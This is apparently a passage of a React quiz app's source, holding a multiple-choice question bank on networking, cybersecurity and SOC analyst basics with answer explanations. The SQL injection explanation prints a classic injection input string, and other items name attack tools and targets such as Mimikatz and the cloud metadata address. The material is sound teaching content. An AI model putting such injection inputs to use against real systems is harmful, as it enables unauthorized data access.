import { useState, useEffect, useCallback, useRef } from "react";

/* ─── CSS ANIMATIONS INJECTED ONCE ──────────────────────────── */
const CSS = `
@import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;600;700&family=Inter:wght@400;500;600;700;800;900&display=swap');
*{box-sizing:border-box;margin:0;padding:0;}
html,body{background:#060b16;font-family:'Inter',sans-serif;min-height:100%;}
@keyframes fadeSlideIn{from{opacity:0;transform:translateY(18px)}to{opacity:1;transform:translateY(0)}}
@keyframes fadeSlideOut{from{opacity:1;transform:translateY(0)}to{opacity:0;transform:translateY(-14px)}}
@keyframes glow{0%,100%{box-shadow:0 0 10px #10b98140}50%{box-shadow:0 0 26px #10b98190}}
@keyframes streakPop{0%{transform:scale(0.4);opacity:0}55%{transform:scale(1.35)}100%{transform:scale(1);opacity:1}}
@keyframes timerWarn{0%,100%{opacity:1}50%{opacity:0.4}}
@keyframes float{0%,100%{transform:translateY(0)}50%{transform:translateY(-7px)}}
@keyframes optIn{from{opacity:0;transform:translateX(-12px)}to{opacity:1;transform:translateX(0)}}
@keyframes gradientShift{0%{background-position:0% 50%}50%{background-position:100% 50%}100%{background-position:0% 50%}}
@keyframes wrongShake{0%,100%{transform:translateX(0)}20%,60%{transform:translateX(-5px)}40%,80%{transform:translateX(5px)}}
@keyframes correctPop{0%{transform:scale(1)}40%{transform:scale(1.03)}100%{transform:scale(1)}}
@keyframes badgePop{from{transform:scale(0);opacity:0}to{transform:scale(1);opacity:1}}
.opt-anim{animation:optIn 0.2s ease both}
.q-enter{animation:fadeSlideIn 0.28s ease both}
.wrong-anim{animation:wrongShake 0.35s ease}
.correct-anim{animation:correctPop 0.35s ease}
button:hover{filter:brightness(1.12)}
button:active{transform:scale(0.96)!important}
::-webkit-scrollbar{width:5px;height:5px}
::-webkit-scrollbar-track{background:#080f1e}
::-webkit-scrollbar-thumb{background:#1e3050;border-radius:4px}
::-webkit-scrollbar-thumb:hover{background:#264070}
.gradient-text{background:linear-gradient(135deg,#00d4ff,#a78bfa,#f87171);background-size:200% 200%;-webkit-background-clip:text;-webkit-text-fill-color:transparent;animation:gradientShift 4s ease infinite}
.hover-lift{transition:transform 0.16s,box-shadow 0.16s}
.hover-lift:hover{transform:translateY(-2px);box-shadow:0 6px 20px #00000040}
`;

/* ─── QUESTION BANK (500+ questions) ────────────────────────── */
const RAW_QUESTIONS = [
  // ── NETWORKING BASIC ──
  {id:1,cat:"networking",diff:"basic",q:"Which OSI layer handles routing packets between networks?",opts:["Data Link","Network","Transport","Session"],ans:1,exp:"Layer 3 (Network) handles logical addressing and routing. Routers operate here using IP addresses."},
  {id:2,cat:"networking",diff:"basic",q:"What does DNS stand for?",opts:["Data Network System","Domain Name System","Dynamic Node Service","Distributed Name Server"],ans:1,exp:"DNS (Domain Name System) translates human-readable domain names into IP addresses."},
  {id:3,cat:"networking",diff:"basic",q:"Which protocol is connection-oriented and guarantees delivery?",opts:["UDP","ICMP","TCP","ARP"],ans:2,exp:"TCP uses a 3-way handshake and acknowledgments to guarantee reliable, ordered delivery."},
  {id:4,cat:"networking",diff:"basic",q:"What is the default port for HTTPS?",opts:["80","8080","443","8443"],ans:2,exp:"HTTPS runs on port 443. HTTP uses port 80."},
  {id:5,cat:"networking",diff:"basic",q:"Which device forwards frames using MAC address tables?",opts:["Router","Switch","Hub","Firewall"],ans:1,exp:"A switch operates at Layer 2 and uses MAC address tables to forward Ethernet frames to the correct port only."},
  {id:6,cat:"networking",diff:"basic",q:"What does ARP resolve?",opts:["Domain names to IPs","IPs to MAC addresses","MAC addresses to hostnames","Ports to protocols"],ans:1,exp:"ARP (Address Resolution Protocol) maps an IP address to the corresponding MAC address on a local network segment."},
  {id:7,cat:"networking",diff:"basic",q:"Which is a valid private IP range per RFC 1918?",opts:["8.8.0.0/16","172.16.0.0/12","100.64.0.0/10","169.254.0.0/16"],ans:1,exp:"172.16.0.0/12 is RFC 1918 private. The three ranges are 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16."},
  {id:8,cat:"networking",diff:"basic",q:"What dotted-decimal mask equals /24?",opts:["255.0.0.0","255.255.0.0","255.255.255.0","255.255.255.128"],ans:2,exp:"/24 = 24 bits set = 255.255.255.0. Allows 254 usable host addresses."},
  {id:9,cat:"networking",diff:"basic",q:"Which protocol auto-assigns IP addresses to devices?",opts:["DNS","DHCP","NAT","SNMP"],ans:1,exp:"DHCP automatically assigns IPs, subnet masks, gateways, and DNS servers to devices."},
  {id:10,cat:"networking",diff:"basic",q:"What is SSH's default port?",opts:["21","22","23","25"],ans:1,exp:"SSH uses port 22. It replaced Telnet (port 23) with encrypted remote access."},
  {id:11,cat:"networking",diff:"basic",q:"What is the loopback IP address?",opts:["0.0.0.0","255.255.255.255","127.0.0.1","192.168.0.1"],ans:2,exp:"127.0.0.1 is the loopback address — traffic sent here stays on the local machine, used for testing."},
  {id:12,cat:"networking",diff:"basic",q:"FTP uses which port for control commands?",opts:["20","21","22","23"],ans:1,exp:"FTP uses port 21 for control and port 20 for data. Credentials are sent in cleartext — use SFTP instead."},
  {id:13,cat:"networking",diff:"basic",q:"What does ICMP stand for?",opts:["Internet Connection Messaging Protocol","Internet Control Message Protocol","Internal Communication Module Protocol","Integrated Circuit Message Protocol"],ans:1,exp:"ICMP is used for diagnostics and error reporting. Ping and traceroute rely on ICMP."},
  {id:14,cat:"networking",diff:"basic",q:"Which protocol retrieves email while keeping it on the server?",opts:["SMTP","POP3","IMAP","FTP"],ans:2,exp:"IMAP keeps email on the server, enabling multi-device access. POP3 downloads and deletes it."},
  {id:15,cat:"networking",diff:"basic",q:"A hub differs from a switch because a hub:",opts:["Routes packets using IP","Forwards frames only to the destination","Broadcasts frames to all ports","Operates at Layer 3"],ans:2,exp:"A hub broadcasts every frame to all ports. A switch uses MAC tables to send frames only to the correct destination port."},
  {id:16,cat:"networking",diff:"basic",q:"What is the broadcast address of 192.168.1.0/24?",opts:["192.168.1.0","192.168.1.1","192.168.1.254","192.168.1.255"],ans:3,exp:"The broadcast address is the last address in a subnet. For /24 it's .255 — packets here reach all hosts."},
  {id:17,cat:"networking",diff:"basic",q:"Which protocol synchronizes clocks across network devices?",opts:["SNMP","NTP","LDAP","Syslog"],ans:1,exp:"NTP (Network Time Protocol) synchronizes clocks. Accurate timestamps are critical for SIEM log correlation."},
  {id:18,cat:"networking",diff:"basic",q:"What is RDP used for?",opts:["Remote file transfer","GUI-based remote access to Windows machines","Encrypted VPN tunneling","Network device management"],ans:1,exp:"RDP (Remote Desktop Protocol) provides GUI remote access to Windows on port 3389. Frequently targeted when exposed to the internet."},
  {id:19,cat:"networking",diff:"basic",q:"What is the purpose of a default gateway?",opts:["Assign local IP addresses","Forward traffic destined for other networks","Resolve hostnames to IPs","Filter incoming packets"],ans:1,exp:"The default gateway is the router forwarding packets when the destination IP is outside the local subnet."},
  {id:20,cat:"networking",diff:"basic",q:"How many usable host addresses does a /30 provide?",opts:["2","4","6","8"],ans:0,exp:"/30 = 4 total addresses, 2 reserved (network + broadcast) = 2 usable. Common for point-to-point links."},

  // ── NETWORKING INTERMEDIATE ──
  {id:21,cat:"networking",diff:"intermediate",q:"What problem does STP (Spanning Tree Protocol) solve?",opts:["VLAN misconfiguration","Layer 2 switching loops that cause broadcast storms","IP address conflicts","Router convergence delays"],ans:1,exp:"STP prevents Layer 2 loops by blocking redundant switch paths, keeping only the best path active."},
  {id:22,cat:"networking",diff:"intermediate",q:"Which TCP flag initiates a connection?",opts:["ACK","FIN","SYN","RST"],ans:2,exp:"SYN initiates the TCP 3-way handshake: SYN → SYN-ACK → ACK."},
  {id:23,cat:"networking",diff:"intermediate",q:"What is NAT's primary function?",opts:["Encrypt inter-network traffic","Map private IPs to a public IP for internet access","Authenticate network devices","Speed up IP routing"],ans:1,exp:"NAT (Network Address Translation) allows many private-IP devices to share a single public IP."},
  {id:24,cat:"networking",diff:"intermediate",q:"What does port mirroring (SPAN) do?",opts:["Blocks traffic on a port","Copies port traffic to another port for analysis","Assigns multiple VLANs to one port","Encrypts switch uplink traffic"],ans:1,exp:"SPAN copies all traffic from a monitored port to another where an IDS or analyzer can inspect it without blocking flow."},
  {id:25,cat:"networking",diff:"intermediate",q:"Which port does SMB use and why is it dangerous?",opts:["Port 443 — encrypted web","Port 445 — Windows file sharing","Port 3389 — remote desktop","Port 53 — DNS queries"],ans:1,exp:"SMB uses 445. EternalBlue (CVE-2017-0144) exploited SMB, enabling WannaCry to self-propagate across networks."},
  {id:26,cat:"networking",diff:"intermediate",q:"What is a VLAN trunk port?",opts:["A port carrying traffic for one VLAN only","A high-speed uplink port","A port carrying multiple VLANs using 802.1Q tagging","A management-only access port"],ans:2,exp:"A trunk port carries tagged traffic for multiple VLANs using 802.1Q. Access ports carry untagged single-VLAN traffic."},
  {id:27,cat:"networking",diff:"intermediate",q:"What type of DNS record maps a hostname to an IPv4 address?",opts:["MX","AAAA","A","CNAME"],ans:2,exp:"An A record maps hostname → IPv4. AAAA → IPv6. MX → mail server. CNAME → alias."},
  {id:28,cat:"networking",diff:"intermediate",q:"What is 'split tunneling' in a VPN context?",opts:["Running two VPNs simultaneously","Some traffic goes through VPN; the rest goes direct to internet","Splitting encryption keys","Using different VPN protocols per connection"],ans:1,exp:"Split tunneling routes only certain traffic (e.g., corporate) through the VPN while other traffic (e.g., streaming) goes direct."},
  {id:29,cat:"networking",diff:"intermediate",q:"What does a stateful firewall track that stateless doesn't?",opts:["Source IP address","Destination port number","TCP connection state","Packet size"],ans:2,exp:"Stateful firewalls track connection state (SYN_SENT, ESTABLISHED). Packets not matching a valid session are dropped."},
  {id:30,cat:"networking",diff:"intermediate",q:"What is DHCP relay agent used for?",opts:["Assign static IPs locally","Forward DHCP broadcasts across routers to a centralized DHCP server","Block rogue DHCP servers","Encrypt DHCP communications"],ans:1,exp:"DHCP relay forwards broadcast DHCP requests across routers to a DHCP server on a different subnet."},
  {id:31,cat:"networking",diff:"intermediate",q:"What is 802.1Q?",opts:["A wireless encryption standard","A standard inserting a VLAN tag into Ethernet frames for trunk links","A port authentication framework","A Layer 3 routing protocol"],ans:1,exp:"802.1Q inserts a 4-byte VLAN tag (with 12-bit VLAN ID) into Ethernet frames, enabling multiple VLANs on one trunk link."},
  {id:32,cat:"networking",diff:"intermediate",q:"What is OSPF used for?",opts:["Assigning IPs to hosts","Translating IPs to MACs","Routing packets within an autonomous system","Exchanging routing info between ASes"],ans:2,exp:"OSPF (Open Shortest Path First) is a link-state IGP using Dijkstra's algorithm to find shortest paths within one AS."},
  {id:33,cat:"networking",diff:"intermediate",q:"What does QoS provide?",opts:["Encrypts all traffic types equally","Prioritizes certain traffic for performance","Blocks unauthorized traffic","Logs all network connections"],ans:1,exp:"QoS (Quality of Service) prioritizes traffic types (e.g., VoIP over downloads) to ensure latency-sensitive apps get bandwidth."},
  {id:34,cat:"networking",diff:"intermediate",q:"What is a DMZ in network architecture?",opts:["An encrypted internal segment","A zone hosting public-facing servers isolated from the internal network","A backup network for DR","A VLAN for admin devices only"],ans:1,exp:"A DMZ hosts internet-facing services (web, email) separated from internal systems by firewalls. A compromised DMZ host can't directly reach internal systems."},
  {id:35,cat:"networking",diff:"intermediate",q:"What does SNMP use port 161 for?",opts:["Email relay","Network device polling and management","DNS zone transfers","File sharing"],ans:1,exp:"SNMP uses UDP 161 for polling and 162 for traps. SNMPv1/v2c transmit community strings in cleartext; SNMPv3 adds auth/encryption."},

  // ── NETWORKING ADVANCED ──
  {id:36,cat:"networking",diff:"advanced",q:"What does BGP AS-PATH accomplish?",opts:["Determines route bandwidth","Prevents loops and helps select shortest AS path","Assigns route priority via MED","Tracks prefix origin"],ans:1,exp:"AS-PATH lists traversed ASes. Prevents loops (router rejects own AS) and enables shortest-path selection."},
  {id:37,cat:"networking",diff:"advanced",q:"What attack exploits CAM table overflow on a switch?",opts:["ARP Poisoning","MAC Flooding","VLAN Hopping","STP Manipulation"],ans:1,exp:"MAC Flooding sends thousands of fake MACs to overflow the CAM table, forcing fail-open (broadcast all), enabling sniffing."},
  {id:38,cat:"networking",diff:"advanced",q:"What is DNS tunneling used for by attackers?",opts:["Speed up internal resolution","Exfiltrate data or establish C2 via DNS queries","Bypass DHCP assignment","Cache internal hostnames"],ans:1,exp:"DNS tunneling encodes data in DNS queries/responses to bypass firewalls. DNS is rarely blocked, making it ideal for covert C2."},
  {id:39,cat:"networking",diff:"advanced",q:"What is a VLAN hopping attack?",opts:["Injecting routes to bypass segmentation","Sending double-tagged 802.1Q frames to reach a target VLAN","Flooding the CAM table to disable VLAN filtering","ARP spoofing between VLANs"],ans:1,exp:"VLAN hopping uses double-tagged frames to reach a different VLAN. Mitigated by setting native VLAN to unused ID, disabling DTP."},
  {id:40,cat:"networking",diff:"advanced",q:"What is RPKI designed to prevent?",opts:["DNS cache poisoning","BGP hijacking by validating route origin cryptographically","ARP spoofing at scale","ICMP flood attacks"],ans:1,exp:"RPKI (Resource Public Key Infrastructure) ties IP blocks to cryptographic certs, enabling Route Origin Validation to block BGP hijacking."},
  {id:41,cat:"networking",diff:"advanced",q:"What does 802.1X enforce?",opts:["VLAN tagging on trunk ports","Port-based NAC — devices authenticate before network access is granted","Spanning tree convergence","QoS marking on ingress"],ans:1,exp:"802.1X enforces NAC using EAP and a RADIUS server. Unknown devices are blocked or placed in a quarantine VLAN."},
  {id:42,cat:"networking",diff:"advanced",q:"What is a SYN flood and how do SYN cookies mitigate it?",opts:["Floods DNS with recursive queries — mitigated by DNSSEC","Sends many SYN packets without completing handshakes, exhausting server state — SYN cookies encode state in the sequence number","Floods switch ports — mitigated by storm control","Overwhelms routing tables — mitigated by BGP prefix limits"],ans:1,exp:"SYN flood fills the connection table. SYN cookies encode session state in the SYN-ACK sequence number, removing need for state storage."},
  {id:43,cat:"networking",diff:"advanced",q:"What is anycast addressing used for?",opts:["Sending packets to all nodes simultaneously","Routing clients to the nearest instance of a service sharing the same IP","Assigning a single IP to a cluster","Providing IPv6 to IPv4 translation"],ans:1,exp:"Anycast assigns the same IP to many servers globally. BGP routes clients to the nearest/best instance — used by CDNs and DNS roots."},
  {id:44,cat:"networking",diff:"advanced",q:"What is BGP hijacking?",opts:["Disrupting BGP sessions with RST packets","Announcing IP prefixes your AS does not own to divert internet traffic","Flooding a BGP router with UPDATE messages","Stealing BGP community strings"],ans:1,exp:"BGP hijacking announces unowned prefixes, misdirecting internet traffic for interception or outage. Mitigated by RPKI."},
  {id:45,cat:"networking",diff:"advanced",q:"What is a gratuitous ARP and how is it abused?",opts:["An ARP reply sent without a request — abused to poison ARP caches with attacker MAC addresses","An encrypted ARP — abused to bypass dynamic ARP inspection","An ARP flood — abused to crash switches","A reverse ARP — abused for MAC impersonation"],ans:0,exp:"Gratuitous ARP is unsolicited. Hosts update their cache upon receiving it. Attackers send fake gratuitous ARPs to redirect traffic through themselves (MITM)."},

  // ── CYBERSECURITY BASIC ──
  {id:46,cat:"cybersecurity",diff:"basic",q:"What does CIA Triad stand for?",opts:["Control, Integrity, Accountability","Confidentiality, Integrity, Availability","Compliance, Identity, Authorization","Confidentiality, Identity, Accountability"],ans:1,exp:"CIA Triad: Confidentiality (only authorized access), Integrity (data unchanged), Availability (accessible when needed)."},
  {id:47,cat:"cybersecurity",diff:"basic",q:"What is phishing?",opts:["A network scanning technique","SQL injection through email","Fraudulent communications to steal credentials or deliver malware","A method to crack password hashes"],ans:2,exp:"Phishing uses deceptive emails mimicking trusted sources to trick users into revealing credentials or clicking malicious links."},
  {id:48,cat:"cybersecurity",diff:"basic",q:"Which is a true MFA example?",opts:["Username and password only","Password and a biometric scan","Two different passwords","PIN and username"],ans:1,exp:"MFA requires two different factor types: know (password) + are (biometric). Two passwords are the same factor type — not MFA."},
  {id:49,cat:"cybersecurity",diff:"basic",q:"What is ransomware?",opts:["Software monitoring employee activity","Malware encrypting files and demanding payment for the decryption key","A network scanner","A tool for legitimate backup"],ans:1,exp:"Ransomware encrypts victim files and demands payment (usually crypto) for the key. Examples: WannaCry, LockBit, REvil."},
  {id:50,cat:"cybersecurity",diff:"basic",q:"What does 'least privilege' mean?",opts:["Users get minimum access rights required for their role","The simplest security control is used","Admins use basic passwords","Systems with fewer resources get more protection"],ans:0,exp:"Least privilege grants only the access needed for the job. Limits blast radius if a credential is compromised."},
  {id:51,cat:"cybersecurity",diff:"basic",q:"What is a trojan horse in cybersecurity?",opts:["A vulnerability in legacy software","Malware disguised as legitimate software that grants attacker access","A network bandwidth attack","A type of SQL injection"],ans:1,exp:"A Trojan disguises itself as legitimate software but secretly provides backdoor access. Unlike worms, Trojans don't self-replicate."},
  {id:52,cat:"cybersecurity",diff:"basic",q:"What is a keylogger?",opts:["A tool logging failed logins","Software or hardware recording keystrokes to capture passwords and sensitive data","A network monitoring tool","A firewall logging blocked connections"],ans:1,exp:"Keyloggers capture every keystroke — passwords, card numbers, messages. Can be software (silent install) or hardware (physical device on keyboard)."},
  {id:53,cat:"cybersecurity",diff:"basic",q:"What is the difference between a virus and a worm?",opts:["They are identical — both require user action","A virus needs a host file and user action; a worm self-replicates without user interaction","A virus spreads via email; a worm via USB","A worm is benign"],ans:1,exp:"Virus: needs a host file + user to execute. Worm: self-replicates across networks automatically. No user action needed."},
  {id:54,cat:"cybersecurity",diff:"basic",q:"What is a botnet?",opts:["A secure VPN network","A collection of infected machines controlled by an attacker for malicious purposes","A legitimate CDN","A firewall cluster"],ans:1,exp:"A botnet is infected devices controlled by an attacker via C2 server. Used for DDoS, spam, credential stuffing, cryptomining."},
  {id:55,cat:"cybersecurity",diff:"basic",q:"What does IDS do compared to IPS?",opts:["IDS blocks threats; IPS only alerts","IDS monitors and alerts; IPS monitors and actively blocks","IDS is hardware-only; IPS is software-only","They are identical"],ans:1,exp:"IDS passively monitors and alerts. IPS sits inline and actively blocks detected threats. IPS trades false-positive risk for proactive defense."},
  {id:56,cat:"cybersecurity",diff:"basic",q:"What is social engineering?",opts:["Building social media profiles for OSINT","Manipulating people psychologically to reveal information or perform actions that compromise security","Automated security awareness training","Studying social media for threat intelligence"],ans:1,exp:"Social engineering exploits human psychology rather than technical flaws: phishing, pretexting, baiting, vishing, tailgating."},
  {id:57,cat:"cybersecurity",diff:"basic",q:"What does 'data at rest' mean?",opts:["Data being transmitted over a network","Data stored on devices or media not currently being transferred","Temporary data in RAM","Archived log files only"],ans:1,exp:"Data at rest = inactive stored data (drives, SSDs, databases). Encrypt with AES-256, BitLocker etc. to protect against physical theft."},
  {id:58,cat:"cybersecurity",diff:"basic",q:"What is a security patch?",opts:["A type of encryption algorithm","A software update fixing known security vulnerabilities","A network configuration change","A firewall rule template"],ans:1,exp:"A patch fixes known vulnerabilities. Unpatched systems cause major breaches — WannaCry exploited an already-patched Windows flaw."},
  {id:59,cat:"cybersecurity",diff:"basic",q:"What is tailgating in physical security?",opts:["Tracking employee online activity","Gaining unauthorized access by following an authorized person through a secured door","Following a vehicle","A social engineering phone call"],ans:1,exp:"Tailgating exploits politeness — attacker follows an authorized person through a secured door. Mitigated by mantraps and awareness training."},
  {id:60,cat:"cybersecurity",diff:"basic",q:"What is the purpose of encryption?",opts:["Speed up data transmission","Make data unreadable without the correct key to protect confidentiality","Detect intrusions in real time","Block malicious IPs"],ans:1,exp:"Encryption transforms plaintext to ciphertext. Without the key, data is unreadable — protecting confidentiality during storage and transmission."},

  // ── CYBERSECURITY INTERMEDIATE ──
  {id:61,cat:"cybersecurity",diff:"intermediate",q:"What is a CVE?",opts:["A firewall rule type","A public identifier for a known security vulnerability","A network scanning tool","A certificate validation error"],ans:1,exp:"CVE (Common Vulnerability and Exposure) uniquely identifies a known security flaw. Each has an ID (e.g., CVE-2021-44228) and CVSS severity score."},
  {id:62,cat:"cybersecurity",diff:"intermediate",q:"What does CVSS score measure?",opts:["Network bandwidth consumed by an attack","Vulnerability severity on a 0–10 scale based on exploitability and impact","Number of systems affected","Time to patch a vulnerability"],ans:1,exp:"CVSS rates severity 0–10. Factors: attack vector, complexity, privileges required, user interaction, impact on CIA. Critical = 9.0–10.0."},
  {id:63,cat:"cybersecurity",diff:"intermediate",q:"What is defense in depth?",opts:["Using the single strongest security control available","Layering multiple security controls so failure of one doesn't expose the system","Encrypting at every OSI layer","Deploying firewalls at perimeter only"],ans:1,exp:"Defense in depth uses overlapping security layers. If email filter misses a phishing email, EDR catches execution. Multiple layers = multiple chances to catch attackers."},
  {id:64,cat:"cybersecurity",diff:"intermediate",q:"What is a zero-day vulnerability?",opts:["Fixed the same day it was found","Known for years without a patch","A flaw with no patch available — exploited before the vendor knows","A low-severity flaw with CVSS score of zero"],ans:2,exp:"A zero-day has no patch yet. The vendor either doesn't know or hasn't had time to fix it. Attackers exploit it with zero days for defense."},
  {id:65,cat:"cybersecurity",diff:"intermediate",q:"What is SQL injection?",opts:["Injecting JavaScript into web pages","Inserting malicious SQL into input fields to manipulate database queries","Overflowing a database buffer","Brute-forcing database credentials"],ans:1,exp:"SQLi injects SQL code (e.g., ' OR 1=1 --) into inputs. If the app doesn't sanitize, the DB executes it — exposing all data. Prevented by parameterized queries."},
  {id:66,cat:"cybersecurity",diff:"intermediate",q:"What is Cross-Site Scripting (XSS)?",opts:["Injecting SQL via a web form","Injecting malicious scripts into web pages that execute in other users' browsers","Intercepting HTTP between client and server","Forging HTTP requests from authenticated users"],ans:1,exp:"XSS injects scripts into pages. When victims load the page, scripts run in their browser — stealing sessions, credentials, or performing actions as them."},
  {id:67,cat:"cybersecurity",diff:"intermediate",q:"What does SPF do?",opts:["Signs email headers cryptographically","Specifies authorized mail servers for a domain to detect spoofed senders","Defines what happens when DKIM/SPF fail","Scans attachments for malware"],ans:1,exp:"SPF publishes a DNS record listing authorized sending IPs for a domain. Receivers check if the sender IP is on the list to detect spoofing."},
  {id:68,cat:"cybersecurity",diff:"intermediate",q:"What is DKIM's role?",opts:["Specify sending servers for a domain","Add a cryptographic signature to email headers proving it wasn't altered in transit","Define DMARC policy actions","Block spam based on content"],ans:1,exp:"DKIM signs email headers with the sender's private key. Receivers verify with the public key from DNS, confirming the email's authenticity and integrity."},
  {id:69,cat:"cybersecurity",diff:"intermediate",q:"What is ARP spoofing?",opts:["Flooding a switch's MAC table","Sending fake ARP replies to associate attacker MAC with a legitimate IP, intercepting traffic","Broadcasting ARP to scan for hosts","Modifying ARP cache to block network access"],ans:1,exp:"ARP spoofing sends gratuitous ARPs mapping attacker's MAC to the gateway's IP. Victims send traffic to the attacker instead — MITM."},
  {id:70,cat:"cybersecurity",diff:"intermediate",q:"What is a rainbow table attack?",opts:["Brute-forcing with random combinations","Using precomputed hash-to-password tables to reverse hashes quickly","Guessing passwords from personal information","Intercepting hashes from network traffic"],ans:1,exp:"Rainbow tables are precomputed hash→password mappings. Makes cracking fast. Countered by salting — adding random unique values before hashing."},
  {id:71,cat:"cybersecurity",diff:"intermediate",q:"What is the purpose of salting passwords?",opts:["Make passwords more memorable","Add a random unique value before hashing to prevent rainbow table attacks","Encrypt passwords with a symmetric key","Increase password length automatically"],ans:1,exp:"A salt is random data added to each password before hashing. Identical passwords produce different hashes. Defeats batch cracking and rainbow tables."},
  {id:72,cat:"cybersecurity",diff:"intermediate",q:"What is a CSRF attack?",opts:["Injecting SQL via forms","Tricking an authenticated user's browser into sending forged requests to a trusted site","Stealing cookies via script injection","Intercepting session tokens in transit"],ans:1,exp:"CSRF exploits a victim's active session to perform unauthorized actions on a trusted site without their knowledge. Prevented by CSRF tokens and SameSite cookies."},
  {id:73,cat:"cybersecurity",diff:"intermediate",q:"What is a watering hole attack?",opts:["DDoS targeting a specific website","Compromising a website the target frequently visits to deliver drive-by malware","Phishing specific individuals","Intercepting data from industrial water systems"],ans:1,exp:"Watering hole compromises a site the target audience visits. When they browse, malware is silently downloaded. Exploits trust in familiar sites."},
  {id:74,cat:"cybersecurity",diff:"intermediate",q:"What is credential stuffing?",opts:["Brute-forcing all password combinations","Using breached credential lists from other sites to attempt logins, exploiting password reuse","GPU-accelerated hash cracking","Guessing passwords from personal info"],ans:1,exp:"Credential stuffing uses stolen username/password pairs from breaches and tries them on other services. Effective because many users reuse passwords. Mitigated by MFA."},
  {id:75,cat:"cybersecurity",diff:"intermediate",q:"What is steganography in cybersecurity?",opts:["Encrypting files with a strong algorithm","Hiding malicious data inside innocent-looking files like images or audio","Obfuscating code to evade antivirus","Creating fake file extensions"],ans:1,exp:"Steganography hides data within other files (images, audio, video) without visibly changing them. Used for exfiltration or hiding payloads."},

  // ── CYBERSECURITY ADVANCED ──
  {id:76,cat:"cybersecurity",diff:"advanced",q:"What is DMARC's primary function?",opts:["Encrypt email content in transit","Define what action to take when emails fail SPF/DKIM checks","Sign email headers with HMAC","Block spam at the gateway"],ans:1,exp:"DMARC tells receivers what to do when email fails SPF/DKIM: none (report), quarantine (junk), or reject (block)."},
  {id:77,cat:"cybersecurity",diff:"advanced",q:"What is a supply chain attack?",opts:["Attacking a company's physical inventory","Compromising software or hardware in the vendor's development/distribution process before delivery","A DDoS targeting e-commerce","Social engineering targeting procurement"],ans:1,exp:"Supply chain attacks compromise trusted software or hardware before delivery. Examples: SolarWinds (2020), XZ Utils backdoor (2024)."},
  {id:78,cat:"cybersecurity",diff:"advanced",q:"What does 'living off the land' (LotL) mean?",opts:["Attackers physically access server rooms","Using legitimate OS tools (PowerShell, WMI, certutil) to avoid detection","Hiding malware inside images","Long-term reconnaissance before attacking"],ans:1,exp:"LotL uses built-in OS tools for malicious purposes — blending with normal admin activity and evading signature-based AV."},
  {id:79,cat:"cybersecurity",diff:"advanced",q:"What is Mimikatz primarily used for?",opts:["Network scanning and port discovery","Extracting plaintext passwords, NTLM hashes, and Kerberos tickets from Windows LSASS memory","Decompiling Windows executables","Bypassing Windows Defender signatures"],ans:1,exp:"Mimikatz extracts credentials from LSASS: plaintext passwords (if WDigest enabled), NTLM hashes, Kerberos tickets. Enables PtH, PtT, and Golden Ticket attacks."},
  {id:80,cat:"cybersecurity",diff:"advanced",q:"What is an SSRF attack?",opts:["Forging HTTP session cookies","Tricking a server into making requests to internal resources on the attacker's behalf","Server-side script injection via templates","Exploiting server caching to poison responses"],ans:1,exp:"SSRF tricks the server into issuing requests to internal services (e.g., AWS metadata at 169.254.169.254) — can leak credentials or access internal APIs."},
  {id:81,cat:"cybersecurity",diff:"advanced",q:"What is insecure deserialization?",opts:["Decrypting with a weak algorithm","Exploiting the deserialization process to execute arbitrary code via manipulated serialized objects","Storing sensitive data in cleartext serialized form","Using insecure serialization instead of encryption"],ans:1,exp:"Untrusted serialized data triggers code execution, privilege escalation, or injection during deserialization. OWASP Top 10 category."},
  {id:82,cat:"cybersecurity",diff:"advanced",q:"What is a timing attack in cryptography?",opts:["Attacking during peak hours","Exploiting execution time variations to infer secret values like cryptographic keys","Replaying time-stamped auth tokens","Synchronizing attack tools for simultaneous execution"],ans:1,exp:"Timing attacks measure cryptographic operation durations. String comparison timing reveals key characters. Mitigated by constant-time algorithms."},
  {id:83,cat:"cybersecurity",diff:"advanced",q:"What is homomorphic encryption?",opts:["Encryption producing identical ciphertext for identical plaintext","Encryption allowing computations on encrypted data without decrypting it","Symmetric cipher using the same key for multiple data types","Encryption applied uniformly across all layers"],ans:1,exp:"Homomorphic encryption allows operations on ciphertext that produce results matching what operations on plaintext would give — enabling secure cloud processing."},
  {id:84,cat:"cybersecurity",diff:"advanced",q:"What is a confused deputy attack?",opts:["Tricking an admin into executing an attacker's command","Exploiting a trusted program's authority to perform unauthorized actions on behalf of a less-privileged attacker","Using a departed employee's account","Escalating privileges by confusing the OS about process ownership"],ans:1,exp:"A confused deputy exploits a program with more authority than the attacker (e.g., web server running as root). CSRF is a web example."},
  {id:85,cat:"cybersecurity",diff:"advanced",q:"What is SAML used for?",opts:["API authentication with tokens","SSO — an IdP authenticates the user and sends a SAML assertion to Service Providers","Securing REST APIs","Embedding credentials in XML documents"],ans:1,exp:"SAML (Security Assertion Markup Language) enables SSO. The IdP authenticates once and sends signed assertions to SPs, eliminating per-app passwords."},

  // ── SOC L1 BASIC ──
  {id:86,cat:"soc_l1",diff:"basic",q:"What is an SOC analyst's first step receiving a critical alert?",opts:["Immediately isolate every affected system","Understand what the alert detects and gather context before acting","Call the CISO directly","Delete it if it looks like a false positive"],ans:1,exp:"Context first — understand what triggered the alert, which asset is affected, and the risk. Hasty action without context can cause unnecessary disruption."},
  {id:87,cat:"soc_l1",diff:"basic",q:"What does a SIEM do?",opts:["Block malware on endpoints","Aggregate logs, correlate events, and generate alerts","Scan networks for open ports","Manage firewall rules"],ans:1,exp:"SIEM (Security Information and Event Management) collects logs from all sources, normalizes them, applies correlation rules, and presents alerts to analysts."},
  {id:88,cat:"soc_l1",diff:"basic",q:"What is a false positive?",opts:["A threat that was missed","An alert that fires but no real threat exists","A confirmed security incident","A vulnerability with no exploit"],ans:1,exp:"False positive: alert fires on benign activity. High false positive rates cause alert fatigue and waste analyst time. Rules need tuning."},
  {id:89,cat:"soc_l1",diff:"basic",q:"Windows Event ID 4624 indicates:",opts:["Failed login attempt","Successful user logon","New account created","Privilege escalation"],ans:1,exp:"Event 4624 = successful logon. Event 4625 = failed logon. Both are critical for detecting unauthorized access."},
  {id:90,cat:"soc_l1",diff:"basic",q:"What is an IOC?",opts:["An incident response checklist","Forensic evidence of a breach — IP, hash, domain, registry key","A firewall rule type","A compliance framework"],ans:1,exp:"IOC (Indicator of Compromise) is forensic evidence: malicious IPs, file hashes, domain names, or registry keys linked to malware or breaches."},
